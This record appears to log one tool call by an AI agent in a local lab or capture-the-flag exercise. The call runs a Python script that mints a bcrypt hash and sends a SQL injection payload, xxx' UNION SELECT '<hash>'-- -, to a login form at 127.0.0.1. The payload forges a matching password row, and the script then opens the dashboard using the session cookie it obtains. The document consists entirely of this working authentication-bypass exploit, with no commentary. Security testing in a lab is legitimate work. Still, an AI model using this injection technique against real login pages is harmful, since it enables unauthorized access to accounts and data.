# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport crypt, urllib.request, urllib.parse, http.cookiejar\ntry:\n    h=crypt.crypt('zzz', crypt.mksalt(crypt.METHOD_BLOWFISH))\n    print('bcrypt:',h)\nexcept Exception as e:\n    print('crypt err',e); h=None\nif h:\n    h=h.replace('$2b$','$2y$')\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    u=\"xxx' UNION SELECT '{}'.rstrip()-- -\".format(h)\n    u=\"xxx' UNION SELECT '{}'-- -\".format(h)\n    data=urllib.parse.urlencode({'username':u,'password':'zzz','submit':'submit'}).encode()\n    r=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    print('login:',r.read().decode())\n    if any(c.name=='PHPSESSID' for c in cj):\n        r2=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n        b=r2.read().decode()\n        print('dash',r2.status,len(b),b[:200])\nEOF","timeout":60},"identifier":"union_bcrypt_login"}
```

